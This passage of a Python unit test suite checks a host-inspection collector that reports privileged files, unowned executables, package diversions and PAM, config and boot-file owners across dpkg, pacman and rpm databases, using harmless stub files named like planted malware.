        records = self.run_with(caps={"/usr/bin/ping": {"cap_net_raw": "ep"}})
        privileged = {r["path"]: r for r in records_named(records, "privileged_file")}
        unowned = {r["path"]: r for r in records_named(records, "unowned_executable")}
        # /bin links into /usr: each file is reported once.
        self.assertEqual(len(records_named(records, "privileged_file")), len(privileged))
        self.assertEqual(len(records_named(records, "unowned_executable")), len(unowned))
        self.assertEqual(
            sorted(privileged), ["/usr/bin/passwd", "/usr/bin/ping", "/usr/bin/rootshell"]
        )
        self.assertEqual(privileged["/usr/bin/passwd"]["package"], "coreutils")  # via merged /bin
        self.assertTrue(privileged["/usr/bin/rootshell"]["setuid"])
        self.assertIsNone(privileged["/usr/bin/rootshell"]["package"])
        self.assertEqual(privileged["/usr/bin/ping"]["capabilities"], "cap_net_raw=ep")
        self.assertEqual(
            sorted(unowned),
            [
                "/opt/app/run",
                "/usr/bin/evil",
                "/usr/lib/x86_64-linux-gnu/libhide.so",
                "/usr/local/bin/tool",
            ],
        )
        self.assertTrue(unowned["/usr/local/bin/tool"]["local"])
        self.assertFalse(unowned["/usr/bin/evil"]["local"])
        self.assertEqual(
            unowned["/usr/bin/evil"]["sha256"],
            hashlib.sha256(b"\x7fELF usr/bin/evil").hexdigest(),
        )
        summary = records_named(records, "system_files_summary")[0]
        self.assertEqual(summary["owners"], "dpkg")
        self.assertEqual(summary["merged_dirs"], {"/bin": "/usr/bin"})
        self.assertEqual(sources(records), {})
        self.assertEqual(records[-1]["modules"]["system_files"]["status"], "ok")

    def test_each_kind_has_its_own_limit(self):
        self.fixture()
        records = self.run_with(caps={}, MAX_FILE_FINDINGS=1)
        self.assertEqual(len(records_named(records, "privileged_file")), 1)
        self.assertEqual(len(records_named(records, "unowned_executable")), 1)
        self.assertEqual(
            records_named(records, "system_files_summary")[0]["truncated_reason"], "findings"
        )

    def pacman_fixture(self):
        """The same machine with pacman's database in place of dpkg's."""
        self.fixture()
        os.remove(Path(self.root, "var/lib/dpkg/status"))
        base = "var/lib/pacman/local"
        self.write(f"{base}/coreutils-9.5-1/desc", b"%NAME%\ncoreutils\n\n%ARCH%\nx86_64\n\n")
        self.write(
            f"{base}/coreutils-9.5-1/files",
            b"%FILES%\nusr/\nusr/bin/\nusr/bin/ls\nusr/bin/passwd\nusr/bin/ping\n\n"
            b"%BACKUP%\netc/x\t0\n\n",
        )
        self.write(f"{base}/pam-1.7-1/desc", b"%NAME%\npam\n\n%ARCH%\nx86_64\n\n")
        self.write(
            f"{base}/pam-1.7-1/files",
            b"%FILES%\nusr/\nusr/lib/\nusr/lib/security/\nusr/lib/security/pam_unix.so\n\n",
        )
        self.write("usr/lib/security/pam_unix.so", b"\x7fELF pam_unix").chmod(0o755)

    def test_pacman_owners_find_unowned_files_and_pam_modules(self):
        self.pacman_fixture()
        records = self.run_with(caps={})
        summary = records_named(records, "system_files_summary")[0]
        self.assertEqual((summary["owners"], summary["owners_complete"]), ("pacman", True))
        privileged = {r["path"]: r for r in records_named(records, "privileged_file")}
        self.assertEqual(privileged["/usr/bin/passwd"]["package"], "coreutils")  # via /bin
        unowned = {r["path"] for r in records_named(records, "unowned_executable")}
        self.assertIn("/usr/bin/evil", unowned)
        self.assertNotIn("/usr/bin/ls", unowned)
        self.assertNotIn("/usr/lib/security/pam_unix.so", unowned)
        owners = {r["path"]: r for r in records_named(records, "pam_module_owner")}
        self.assertEqual(
            owners["/usr/lib/security/pam_unix.so"],
            {"path": "/usr/lib/security/pam_unix.so", "package": "pam", "arch": "x86_64"},
        )

    def empty_dpkg_beside_pacman(self, with_info):
        """Arch's dpkg package installs an empty status file; root can make one too. Neither
        may switch the unowned-files check off."""
        self.pacman_fixture()
        self.write("var/lib/dpkg/status", b"")
        shutil.rmtree(Path(self.root, "var/lib/dpkg/info"))
        if with_info:
            Path(self.root, "var/lib/dpkg/info").mkdir()
        records = self.run_with(caps={})
        summary = records_named(records, "system_files_summary")[0]
        self.assertEqual(summary["owners"], "pacman")
        unowned = {r["path"] for r in records_named(records, "unowned_executable")}
        self.assertEqual(unowned & {"/usr/bin/evil", "/usr/bin/ls"}, {"/usr/bin/evil"})
        pam = records_named(records, "pam_owners_summary")[0]
        self.assertTrue(any("dpkg's status file is there" in x for x in pam["problems"]))

    def test_an_empty_dpkg_database_on_arch_gives_way_to_pacmans(self):
        self.empty_dpkg_beside_pacman(with_info=True)

    def test_a_dpkg_status_without_lists_on_arch_gives_way_to_pacmans(self):
        self.empty_dpkg_beside_pacman(with_info=False)

    def test_an_unreadable_dpkg_database_is_a_problem_not_silence(self):
        self.fixture()
        shutil.rmtree(Path(self.root, "var/lib/dpkg/info"))
        records = self.run_with(caps={})
        self.assertIsNone(records_named(records, "system_files_summary")[0]["owners"])
        pam = records_named(records, "pam_owners_summary")[0]
        self.assertIn("couldn't be read", pam["problems"][0])

    def test_pacman_owners_stop_at_the_total_limit(self):
        self.pacman_fixture()
        records = self.run_with(caps={}, MAX_OWNED_PATHS=1)
        summary = records_named(records, "system_files_summary")[0]
        self.assertFalse(summary["owners_complete"])
        pam = records_named(records, "pam_owners_summary")[0]
        self.assertIn("more packaged paths than the limit", pam["problems"])

    def test_a_cut_pacman_files_list_leaves_the_owners_incomplete(self):
        self.pacman_fixture()
        records = self.run_with(caps={}, PACMAN_FILES_BYTES=20)
        summary = records_named(records, "system_files_summary")[0]
        self.assertFalse(summary["owners_complete"])  # the controller then calls none unowned
        pam = records_named(records, "pam_owners_summary")[0]
        self.assertIn("couldn't be read whole", pam["problems"][0])

    def test_without_a_package_manager_nothing_is_called_unowned(self):
        self.fixture()
        os.remove(Path(self.root, "var/lib/dpkg/status"))
        records = self.run_with(caps={})
        self.assertEqual(records_named(records, "unowned_executable"), [])
        self.assertEqual(len(records_named(records, "privileged_file")), 2)
        self.assertIsNone(records_named(records, "system_files_summary")[0]["owners"])

    def test_local_diversion_makes_the_replacement_unowned(self):
        self.fixture()
        with open(Path(self.root, "var/lib/dpkg/info/coreutils.list"), "a") as listing:
            listing.write("/usr/bin/sudo\n")
        self.write("usr/bin/sudo.distrib", b"\x7fELF real sudo").chmod(0o4755)
        self.write("usr/bin/sudo", b"\x7fELF trojan").chmod(0o4755)
        self.write("var/lib/dpkg/diversions", b"/usr/bin/sudo\n/usr/bin/sudo.distrib\n:\n")
        records = self.run_with(caps={})
        found = {r["path"]: r for r in records_named(records, "privileged_file")}
        self.assertIsNone(found["/usr/bin/sudo"]["package"])  # never credited to coreutils
        self.assertEqual(found["/usr/bin/sudo"]["diverted_by"], ":")
        self.assertEqual(found["/usr/bin/sudo.distrib"]["package"], "coreutils")

    def test_package_diversion_credits_the_diverting_package(self):
        self.fixture()
        with open(Path(self.root, "var/lib/dpkg/info/coreutils.list"), "a") as listing:
            listing.write("/usr/bin/vi\n")
        self.write("var/lib/dpkg/info/vim.list", b"/usr/bin/vi\n")
        self.write("usr/bin/vi", b"\x7fELF vim").chmod(0o755)
        self.write("usr/bin/vi.orig", b"\x7fELF vi").chmod(0o755)
        self.write("var/lib/dpkg/diversions", b"/usr/bin/vi\n/usr/bin/vi.orig\nvim\n")
        records = self.run_with(caps={})
        unowned = {r["path"] for r in records_named(records, "unowned_executable")}
        self.assertNotIn("/usr/bin/vi", unowned)
        self.assertNotIn("/usr/bin/vi.orig", unowned)

    def test_diversion_claimed_under_the_merged_usr_path(self):
        # Ubuntu's t64 transition: the old package listed /lib/..., the new
        # one diverts that path and lists the file as /usr/lib/....
        self.fixture()
        os.symlink("usr/lib", Path(self.root, "lib"))
        with open(Path(self.root, "var/lib/dpkg/info/coreutils.list"), "a") as listing:
            listing.write("/lib/x86_64-linux-gnu/libe2p.so.2.3\n")
        self.write(
            "var/lib/dpkg/info/libext2fs2t64.list", b"/usr/lib/x86_64-linux-gnu/libe2p.so.2.3\n"
        )
        self.write("usr/lib/x86_64-linux-gnu/libe2p.so.2.3", b"\x7fELF e2p").chmod(0o644)
        self.write(
            "var/lib/dpkg/diversions",
            b"/lib/x86_64-linux-gnu/libe2p.so.2.3\n"
            b"/lib/x86_64-linux-gnu/libe2p.so.2.3.usr-is-merged\nlibext2fs2t64\n",
        )
        records = self.run_with(caps={})
        unowned = {r["path"] for r in records_named(records, "unowned_executable")}
        self.assertNotIn("/usr/lib/x86_64-linux-gnu/libe2p.so.2.3", unowned)

    def test_damaged_package_database_never_cancels_the_walk(self):
        self.fixture()
        os.remove(Path(self.root, "var/lib/dpkg/status"))
        self.write("var/lib/rpm/rpmdb.sqlite", b"not a database at all")
        records = self.run_with(caps={})
        summary = records_named(records, "system_files_summary")[0]
        self.assertIsNone(summary["owners"])
        self.assertIn("Error", summary["owners_problem"])
        self.assertEqual(len(records_named(records, "privileged_file")), 2)  # still reported
        self.assertEqual(records[-1]["modules"]["system_files"]["status"], "ok")

    def test_a_packaged_file_named_with_a_byte_that_isnt_utf8_is_owned(self):
        self.fixture()
        with open(Path(self.root, "var/lib/dpkg/info/coreutils.list"), "ab") as listing:
            listing.write(b"/usr/bin/caf\xe9\n")
        with open(os.path.join(os.fsencode(self.root), b"usr/bin/caf\xe9"), "wb") as handle:
            handle.write(b"\x7fELF packaged")
        os.chmod(os.path.join(os.fsencode(self.root), b"usr/bin/caf\xe9"), 0o755)  # noqa: S103 - a program, as packaged
        records = self.run_with(caps={})
        unowned = {r["path"] for r in records_named(records, "unowned_executable")}
        self.assertNotIn("/usr/bin/caf\\xe9", unowned)  # the list and the walk agree
        self.assertIn("/usr/bin/evil", unowned)

    def present(self, *paths):
        """PAM module files that are there: owners are sent only for those."""
        for name in paths:
            full = os.path.join(os.fsencode(self.root), os.fsencode(name).lstrip(b"/"))
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "wb") as handle:
                handle.write(b"\x7fELF module")

    def test_pam_module_owners_with_their_architecture(self):
        # #189: the owner of each PAM module file, so the controller can fetch its package.
        self.fixture()
        os.symlink("usr/lib", Path(self.root, "lib"))
        unix = "/lib/x86_64-linux-gnu/security/pam_unix.so"
        self.write(
            "var/lib/dpkg/info/libpam-modules:amd64.list",
            f"/lib/x86_64-linux-gnu/security\n{unix}\n".encode(),
        )
        self.write("var/lib/dpkg/info/libpam-runtime.list", b"/usr/lib/security/pam_extra.so\n")
        self.present(
            "/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "/usr/lib/security/pam_extra.so"
        )
        records = self.run_with(caps={})
        owners = {r["path"]: r for r in records_named(records, "pam_module_owner")}
        self.assertEqual(
            owners,
            {
                "/usr/lib/security/pam_extra.so": {
                    "path": "/usr/lib/security/pam_extra.so",
                    "package": "libpam-runtime",
                },
                "/usr/lib/x86_64-linux-gnu/security/pam_unix.so": {
                    "path": "/usr/lib/x86_64-linux-gnu/security/pam_unix.so",
                    "package": "libpam-modules",
                    "arch": "amd64",
                },
            },
        )  # merged /usr: under the walk's path; nothing outside PAM's directories
        self.assertEqual(
            records_named(records, "pam_owners_summary"), [{"complete": True, "count": 2}]
        )

    def test_config_file_owners_for_the_files_the_checks_read(self):
        # #250: owners of config and start-up files in the places the PAM, persistence and
        # network modules read, so the controller can check a changed one against its package.
        self.fixture()
        self.write(
            "var/lib/dpkg/info/systemd:amd64.list",
            b"/etc/systemd\n/etc/systemd/system.conf\n/etc/other.conf\n/etc/pam.d/sshd\n"
            b"/etc/hosts\n/etc/systemd/gone.conf\n/etc/systemd/system\n",
        )
        os.makedirs(Path(self.root, "etc/systemd/system"), exist_ok=True)
        self.present("/etc/systemd/system.conf", "/etc/other.conf", "/etc/pam.d/sshd", "/etc/hosts")
        records = self.run_with(caps={})
        owners = {r["path"]: r for r in records_named(records, "config_file_owner")}
        # Only files that are there, in the places named; a directory isn't a file to check.
        self.assertEqual(set(owners), {"/etc/systemd/system.conf", "/etc/pam.d/sshd", "/etc/hosts"})
        sshd = {"path": "/etc/pam.d/sshd", "package": "systemd", "arch": "amd64"}
        self.assertEqual(owners["/etc/pam.d/sshd"], sshd)
        self.assertEqual(
            records_named(records, "config_owners_summary"), [{"complete": True, "count": 3}]
        )
        self.assertEqual(
            records_named(records, "pam_owners_summary"), [{"complete": True, "count": 0}]
        )

    def test_boot_files_no_package_owns_are_named(self):
        self.fixture()
        self.write(
            "var/lib/dpkg/info/systemd:amd64.list",
            b"/usr/lib/tmpfiles.d/systemd.conf\n/lib/modprobe.d/systemd.conf\n"
            b"/usr/lib/tmpfiles.d/claimed.conf\n",
        )
        # A line in the list alone checks nothing: the package must have a checksum as well.
        self.write(
            "var/lib/dpkg/info/systemd:amd64.md5sums",
            f"{'a' * 32}  usr/lib/tmpfiles.d/systemd.conf\n"
            f"{'a' * 32}  lib/modprobe.d/systemd.conf\n".encode(),
        )
        os.symlink("usr/lib", Path(self.root, "lib"))
        self.present("/usr/lib/tmpfiles.d/systemd.conf", "/usr/lib/modprobe.d/systemd.conf",
                     "/usr/lib/tmpfiles.d/evil.conf",
                     "/usr/lib/tmpfiles.d/claimed.conf")  # fmt: skip
        [said] = records_named(self.run_with(caps={}), "unowned_boot_files")
        unowned = ["/usr/lib/tmpfiles.d/claimed.conf", "/usr/lib/tmpfiles.d/evil.conf"]
        self.assertEqual(said, {"paths": unowned, "complete": True, "linked": [],
                                "linked_unowned": []})  # fmt: skip
        [said] = records_named(self.run_with(caps={}, MAX_TREE_ENTRIES=1), "unowned_boot_files")
        self.assertIs(said["complete"], False)
        plain = load_collector(self.root).list_directory

        def refused(folder, *rest):
            if folder == "/usr/lib/modprobe.d":
                raise PermissionError(errno.EACCES, "no")
            return plain(folder, *rest)

        [said] = records_named(self.run_with(caps={}, list_directory=refused), "unowned_boot_files")
        self.assertIs(said["complete"], False)
        # Package records not read whole name no file's owner for certain.
        records = self.run_with(caps={}, _dpkg_list_paths=lambda *_: ([], False))
        [said] = records_named(records, "unowned_boot_files")
        self.assertIs(said["complete"], False)
        self.present(*(f"/usr/lib/binfmt.d/{i}.conf" for i in range(3)))
        [said] = records_named(
            self.run_with(caps={}, MAX_UNOWNED_BOOT_FILES=2), "unowned_boot_files"
        )
        self.assertEqual((len(said["paths"]), said["complete"]), (2, False))

    def test_pacman_s_claim_on_a_boot_file_needs_a_checksum_too(self):
        self.pacman_fixture()
        base = "var/lib/pacman/local"
        self.write(f"{base}/kmod-34-1/desc", b"%NAME%\nkmod\n\n%ARCH%\nx86_64\n\n")
        listed = b"%FILES%\nusr/lib/modprobe.d/k.conf\nusr/lib/modprobe.d/claimed.conf\n\n"
        self.write(f"{base}/kmod-34-1/files", listed)
        mtree = b"#mtree\n./usr/lib/modprobe.d/k.conf time=1.0 mode=644 sha256digest="
        self.write(f"{base}/kmod-34-1/mtree", gzip.compress(mtree + b"0" * 64 + b"\n"))
        self.present("/usr/lib/modprobe.d/k.conf", "/usr/lib/modprobe.d/claimed.conf")
        [said] = records_named(self.run_with(caps={}), "unowned_boot_files")
        self.assertEqual(said["paths"], ["/usr/lib/modprobe.d/claimed.conf"])
        self.assertIs(said["complete"], True)

    def test_what_a_unit_s_link_leads_to_in_usr_is_looked_up_too(self):
        """dracut's services on the RHEL family, podman's and netplan's generators."""
        self.fixture()
        self.write("var/lib/dpkg/info/podman.list", b"/usr/libexec/podman/quadlet\n")
        self.write("var/lib/dpkg/info/podman.md5sums",
                   b"a" * 32 + b"  usr/libexec/podman/quadlet\n")  # fmt: skip
        self.present("/usr/libexec/podman/quadlet", "/usr/libexec/nobody", "/opt/x")
        os.link(Path(self.root, "usr/libexec/nobody"), Path(self.root, "opt/y"))  # never hashed
        folder = Path(self.root, "etc/systemd/system-generators")
        folder.mkdir(parents=True)
        for name, target in (("a", "/usr/libexec/podman/quadlet"), ("b", "/usr/libexec/nobody"),
                             ("c", "/opt/x")):  # fmt: skip
            os.symlink(target, folder / name)
        own = Path(self.root, "home/jch/.config/systemd/user")
        own.mkdir(parents=True)
        os.symlink("/usr/libexec/other", own / "x.service")
        autostart = Path(self.root, "home/jch/.config/autostart")
        autostart.mkdir()
        os.symlink("/usr/libexec/other", autostart / "x.desktop")
        self.present("/usr/libexec/daily")
        Path(self.root, "etc/cron.daily").mkdir(exist_ok=True)
        os.symlink("/usr/libexec/daily", Path(self.root, "etc/cron.daily/x"))
        # Behind a file named by its path; never read, by its name.
        self.present("/usr/libexec/x/.bash_history")
        os.symlink("/usr/libexec/x/.bash_history", Path(self.root, "etc/rc.local"))
        self.present("/usr/libexec/other")
        self.write("etc/passwd", b"jch:x:1000:1000::/home/jch:/bin/sh\n")
        collector = load_collector(self.root)
        collector.file_capabilities = lambda absolute: ({}, None)
        records = collect(
            self.root, ["cron", "systemd", "startup", "system_files"], collector=collector
        )
        [said] = records_named(records, "unowned_boot_files")
        self.assertEqual(said, {"paths": [], "complete": True,
                                "linked": ["/usr/libexec/podman/quadlet"],
                                "linked_unowned": ["/usr/libexec/daily", "/usr/libexec/nobody",
                                                   "/usr/libexec/x/.bash_history"]})  # fmt: skip
        # What nobody could look up isn't said to be nobody's.
        real = collector.record_unowned_boot_files

        def unread(run, module, manager, owners, complete, facts, links):
            return real(run, module, manager, owners, False, facts, links)

        collector.record_unowned_boot_files = unread
        records = collect(self.root, ["systemd", "system_files"], collector=collector)
        [said] = records_named(records, "unowned_boot_files")
        self.assertEqual((said["linked_unowned"], said["complete"]), ([], False))
        collector.record_unowned_boot_files = real
        # A planted boot file stays named though a link leads to it as well.
        self.present("/usr/lib/tmpfiles.d/both.conf")
        os.symlink("/usr/lib/tmpfiles.d/both.conf", Path(self.root, "etc/cron.daily/y"))
        records = collect(self.root, ["cron", "system_files"], collector=collector)
        [said] = records_named(records, "unowned_boot_files")
        self.assertEqual(said["paths"], ["/usr/lib/tmpfiles.d/both.conf"])
        self.assertEqual(said["linked_unowned"].count("/usr/lib/tmpfiles.d/both.conf"), 1)
        os.remove(Path(self.root, "usr/lib/tmpfiles.d/both.conf"))
        os.remove(Path(self.root, "etc/cron.daily/y"))
        # Links to many files don't push a planted boot file off the list.
        self.present("/usr/lib/tmpfiles.d/evil.conf")
        collector.MAX_UNOWNED_BOOT_FILES = 1
        records = collect(
            self.root, ["cron", "systemd", "startup", "system_files"], collector=collector
        )
        [said] = records_named(records, "unowned_boot_files")
        self.assertEqual(said["paths"], ["/usr/lib/tmpfiles.d/evil.conf"])
        self.assertEqual(said["linked_unowned"], ["/usr/libexec/daily"])

    def test_repository_file_owners_in_records_of_their_own(self):
        self.fixture()
        mine = ["/etc/yum.repos.d/rocky.repo", "/etc/dnf/dnf.conf", "/etc/yum/vars/infra"]
        self.write(
            "var/lib/dpkg/info/repos.list",
            ("\n".join([*mine, "/etc/yum.repos.d", "/etc/yum.repos.d/gone.repo", "/etc/dnf/x"]))
            .encode() + b"\n",
        )  # fmt: skip
        self.present(*mine, "/etc/dnf/x", "/etc/yum.repos.d/by-hand.repo")
        records = self.run_with(caps={})
        owners = {r["path"]: r["package"] for r in records_named(records, "repository_file_owner")}
        self.assertEqual(owners, dict.fromkeys(mine, "repos"))
        [summary] = records_named(records, "repository_owners_summary")
        self.assertEqual(summary, {"complete": True, "count": 3})
        # dnf.conf is among the package managers' hook files too (HOOK_FILES).
        both = [r["path"] for r in records_named(records, "config_file_owner")]
        self.assertEqual(both, ["/etc/dnf/dnf.conf"])

    def test_skel_copies_dont_crowd_out_the_systems_config_owners(self):
        # Omarchy's package puts many start-up files in /etc/skel: the limit cuts those.
        self.fixture()
        skel = [f"/etc/skel/.config/autostart/app{i}.desktop" for i in range(3)]
        self.write(
            "var/lib/dpkg/info/systemd:amd64.list",
            ("\n".join([*skel, "/etc/systemd/system.conf"]) + "\n").encode(),
        )
        self.present(*skel, "/etc/systemd/system.conf")
        records = self.run_with(caps={}, MAX_CONFIG_OWNERS=2)
        owners = [r["path"] for r in records_named(records, "config_file_owner")]
        self.assertEqual(owners, ["/etc/systemd/system.conf", skel[0]])
        [summary] = records_named(records, "config_owners_summary")
        self.assertEqual((summary["complete"], summary["cut"]), (False, "limit"))

    def test_a_planted_list_line_with_a_nul_is_skipped_not_an_error(self):
        self.fixture()
        self.write(
            "var/lib/dpkg/info/evil.list",
            b"/etc/systemd/a\x00b\n/etc/apt/apt.conf.d/50x\n",
        )
        self.present("/etc/apt/apt.conf.d/50x")
        records = self.run_with(caps={})
        owners = {r["path"] for r in records_named(records, "config_file_owner")}
        self.assertEqual(owners, {"/etc/apt/apt.conf.d/50x"})  # a hook file's owner too
        self.assertEqual(len(records_named(records, "config_owners_summary")), 1)
        self.assertEqual(records[-1]["modules"]["system_files"]["status"], "ok")

    def test_a_diverted_pam_module_is_owned_by_the_diverter_without_an_architecture(self):
        self.fixture()
        unix = "/usr/lib/x86_64-linux-gnu/security/pam_unix.so"
        self.write("var/lib/dpkg/info/libpam-modules:amd64.list", f"{unix}\n".encode())
        self.write("var/lib/dpkg/info/vim.list", f"{unix}\n".encode())
        self.write("var/lib/dpkg/diversions", f"{unix}\n{unix}.real\nvim\n".encode())
        self.present(unix, unix + ".real")
        records = self.run_with(caps={})
        owners = {r["path"]: r for r in records_named(records, "pam_module_owner")}
        # Both lists name it, so the owner is marked as one of several.
        self.assertEqual(
            owners[unix],
            {"path": unix, "package": "vim", "several": True,
             "claims": [{"package": "vim"}, {"package": "libpam-modules", "arch": "amd64"}]},
        )  # fmt: skip
        self.assertEqual(owners[unix + ".real"]["package"], "libpam-modules")
        self.assertEqual(owners[unix + ".real"]["arch"], "amd64")

    def test_pam_owners_unknown_without_a_package_manager_or_past_the_limit(self):
        self.fixture()
        self.write(
            "var/lib/dpkg/info/libpam-modules.list",
            b"/usr/lib/security/pam_a.so\n/usr/lib/security/pam_b.so\n",
        )
        self.present("/usr/lib/security/pam_a.so", "/usr/lib/security/pam_b.so")
        records = self.run_with(caps={}, MAX_PAM_OWNERS=1)
        self.assertEqual(
            records_named(records, "pam_owners_summary"),
            [{"complete": False, "count": 1, "cut": "limit"}],
        )
        os.remove(Path(self.root, "var/lib/dpkg/status"))
        records = self.run_with(caps={})
        self.assertEqual(records_named(records, "pam_module_owner"), [])
        self.assertEqual(
            records_named(records, "pam_owners_summary"),
            [
                {
                    "complete": False,
                    "count": 0,
                    "problems": ["no dpkg, rpm or pacman records were found"],
                }
            ],
        )

    def test_only_the_paths_the_pam_listing_walks_count(self):
        self.fixture()
        self.write(
            "var/lib/dpkg/info/mixed.list",
            b"/usr/lib/jvm/java-17/conf/security/java.policy\n"
            b"/usr/lib/python3/dist-packages/azure/security/x.py\n"
            b"/usr/lib/security/pam_filter/upperLOWER\n"
            b"/usr/lib/security/a/b/too_deep\n"
            b"/usr/lib/security/pam_ok.so\n",
        )
        self.present("/usr/lib/security/pam_filter/upperLOWER", "/usr/lib/security/a/b/too_deep",
                     "/usr/lib/security/pam_ok.so")  # fmt: skip
        records = self.run_with(caps={})
        self.assertEqual(
            sorted(r["path"] for r in records_named(records, "pam_module_owner")),
            ["/usr/lib/security/pam_filter/upperLOWER", "/usr/lib/security/pam_ok.so"],
        )

    def test_exactly_the_limit_is_still_complete(self):
        self.fixture()
        self.write(
            "var/lib/dpkg/info/libpam-modules.list",
            b"/usr/lib/security/pam_a.so\n/usr/lib/security/pam_b.so\n/usr/share/doc/z\n",
        )
        self.present("/usr/lib/security/pam_a.so", "/usr/lib/security/pam_b.so")
        records = self.run_with(caps={}, MAX_PAM_OWNERS=2)
        self.assertEqual(
            records_named(records, "pam_owners_summary"), [{"complete": True, "count": 2}]
        )

    def test_odd_or_huge_names_are_left_out_without_breaking_the_stream(self):
        self.fixture()
        self.write("var/lib/dpkg/info/libpam-good.list", b"/usr/lib/security/pam_good.so\n")
        self.write("var/lib/dpkg/info/evil.list", b"/usr/lib/security/" + b"\x01" * 300_000 + b"\n")
        self.write("var/lib/dpkg/info/" + "p" * 200 + ".list", b"/usr/lib/security/pam_x.so\n")
        self.present("/usr/lib/security/pam_good.so", "/usr/lib/security/pam_x.so")
        records = self.run_with(caps={})
        # The odd package name is said, not dropped (a name dpkg never makes); the
        # huge path names no file that is there.
        self.assertEqual(
            records_named(records, "pam_module_owner"),
            [{"path": "/usr/lib/security/pam_good.so", "package": "libpam-good"},
             {"path": "/usr/lib/security/pam_x.so", "odd_owner": True}],
        )  # fmt: skip
        self.assertEqual(
            records_named(records, "pam_owners_summary"), [{"complete": True, "count": 2}]
        )
        self.assertEqual(records[-1]["modules"]["system_files"]["status"], "ok")

    def test_a_package_diverting_its_own_module_keeps_its_architecture(self):
        # DEP17's merged-/usr protection: libpam-modules diverts its own /lib path.
        self.fixture()
        os.symlink("usr/lib", Path(self.root, "lib"))
        unix = "/usr/lib/x86_64-linux-gnu/security/pam_unix.so"
        self.write("var/lib/dpkg/info/libpam-modules:amd64.list", f"{unix}\n".encode())
        self.write(
            "var/lib/dpkg/diversions",
            b"/lib/x86_64-linux-gnu/security/pam_unix.so\n"
            b"/lib/x86_64-linux-gnu/security/pam_unix.so.usr-is-merged\nlibpam-modules\n",
        )
        self.present(unix)
        records = self.run_with(caps={})
        owners = {r["path"]: r for r in records_named(records, "pam_module_owner")}
        self.assertEqual(owners[unix]["arch"], "amd64")

    def test_rpm_pam_module_owners_carry_the_package_architecture(self):
        self.fixture()
        os.remove(Path(self.root, "var/lib/dpkg/status"))
        import sqlite3

        Path(self.root, "var/lib/rpm").mkdir(parents=True)
        connection = sqlite3.connect(Path(self.root, "var/lib/rpm/rpmdb.sqlite"))
        connection.execute("CREATE TABLE Packages (hnum INTEGER PRIMARY KEY, blob BLOB)")
        for name, arch in (("pam", "x86_64"), ("sssd-client", "x86_64")):
            blob = rpm_header(
                [
                    (1000, 6, name),
                    (1022, 6, arch),
                    (1029, 2, [0]),
                    (1116, 4, [0]),
                    (1117, 8, [f"pam_{name}.so"]),
                    (1118, 8, ["/usr/lib64/security/"]),
                ]
            )
            connection.execute("INSERT INTO Packages (blob) VALUES (?)", (blob,))
        connection.commit()
        connection.close()
        odd = rpm_header(
            [
                (1000, 6, "odd"),
                (1022, 6, "x86_64"),
                (1029, 2, [0]),
                (1116, 4, [0]),
                (1117, 8, ["pam_X.so"]),
                (1118, 8, ["/usr/lib64/security/"]),
            ]
        ).replace(b"pam_X.so", b"pam_\xff.so")  # a name that isn't UTF-8
        connection = sqlite3.connect(Path(self.root, "var/lib/rpm/rpmdb.sqlite"))
        connection.execute("INSERT INTO Packages (blob) VALUES (?)", (odd,))
        connection.commit()
        connection.close()
        self.present("/usr/lib64/security/pam_pam.so", "/usr/lib64/security/pam_sssd-client.so")
        full = os.path.join(os.fsencode(self.root), b"usr/lib64/security/pam_\xff.so")
        with open(full, "wb") as handle:
            handle.write(b"\x7fELF odd")
        records = self.run_with(caps={})
        self.assertEqual(records[-1]["modules"]["system_files"]["status"], "ok")
        owners = {r["path"]: r for r in records_named(records, "pam_module_owner")}
        self.assertEqual(
            owners["/usr/lib64/security/pam_pam.so"],
            {"path": "/usr/lib64/security/pam_pam.so", "package": "pam", "arch": "x86_64"},
        )
        self.assertEqual(owners["/usr/lib64/security/pam_sssd-client.so"]["package"], "sssd-client")
        # A name that isn't UTF-8 is sent the way the walk sends the same path.
        self.assertEqual(owners["/usr/lib64/security/pam_\\xff.so"]["package"], "odd")
        self.assertEqual(
            records_named(records, "pam_owners_summary"), [{"complete": True, "count": 3}]
        )

    def test_made_up_paths_in_a_package_list_don_t_push_a_module_out(self):
        # A list padded with paths that aren't there, sorted before the real module.
        self.fixture()
        fake = b"".join(b"/usr/lib/security/pam_%04d.so\n" % i for i in range(50))
        self.write("var/lib/dpkg/info/padding.list", fake)
        self.write("var/lib/dpkg/info/libpam-modules.list", b"/usr/lib/security/pam_unix.so\n")
        self.present("/usr/lib/security/pam_unix.so")
        records = self.run_with(caps={}, MAX_PAM_OWNERS=5)
        owners = {r["path"]: r for r in records_named(records, "pam_module_owner")}
        self.assertEqual(list(owners), ["/usr/lib/security/pam_unix.so"])
        self.assertEqual(
            records_named(records, "pam_owners_summary"), [{"complete": True, "count": 1}]
        )

    def test_an_odd_name_beside_the_real_owner_doesn_t_drop_it(self):
        self.fixture()
        unix = "/usr/lib/security/pam_unix.so"
        self.write("var/lib/dpkg/info/!x.list", f"{unix}\n".encode())  # sorts first
        self.write("var/lib/dpkg/info/libpam-modules.list", f"{unix}\n".encode())
        self.present(unix)
        records = self.run_with(caps={})
        self.assertEqual(
            records_named(records, "pam_module_owner"),
            [{"path": unix, "package": "libpam-modules", "odd_claims": 1}],
        )  # fmt: skip
        self.assertTrue(records_named(records, "pam_owners_summary")[0]["complete"])

    def test_more_claims_than_the_limit_are_said_to_be_cut(self):
        self.fixture()
        unix = "/usr/lib/security/pam_unix.so"
        for i in range(12):
            self.write(f"var/lib/dpkg/info/a{i:02d}.list", f"{unix}\n".encode())
        self.present(unix)
        owner = records_named(self.run_with(caps={}), "pam_module_owner")[0]
        self.assertTrue(owner["claims_cut"])
        self.assertEqual(len(owner["claims"]), 8)

    def test_why_the_owner_list_is_incomplete_is_said(self):
        self.fixture()
        self.write("var/lib/dpkg/info/libpam-modules.list", b"/usr/lib/security/pam_a.so\n")
        os.link(Path(self.root, "var/lib/dpkg/info/libpam-modules.list"),
                Path(self.root, "var/lib/dpkg/info/linked.list"))  # fmt: skip
        self.present("/usr/lib/security/pam_a.so")
        summary = records_named(self.run_with(caps={}), "pam_owners_summary")[0]
        self.assertFalse(summary["complete"])
        self.assertIn("couldn't be read whole", summary["problems"][0])

    def test_owners_that_couldn_t_be_loaded_say_why(self):
        self.fixture()
        self.write("var/lib/dpkg/info/libpam-modules.list", b"/usr/lib/security/pam_a.so\n")
        self.present("/usr/lib/security/pam_a.so")

        def broken(*args):
            raise ValueError("a damaged database")

        summary = records_named(self.run_with(caps={}, package_owners=broken),
                                "pam_owners_summary")[0]  # fmt: skip
        self.assertFalse(summary["complete"])
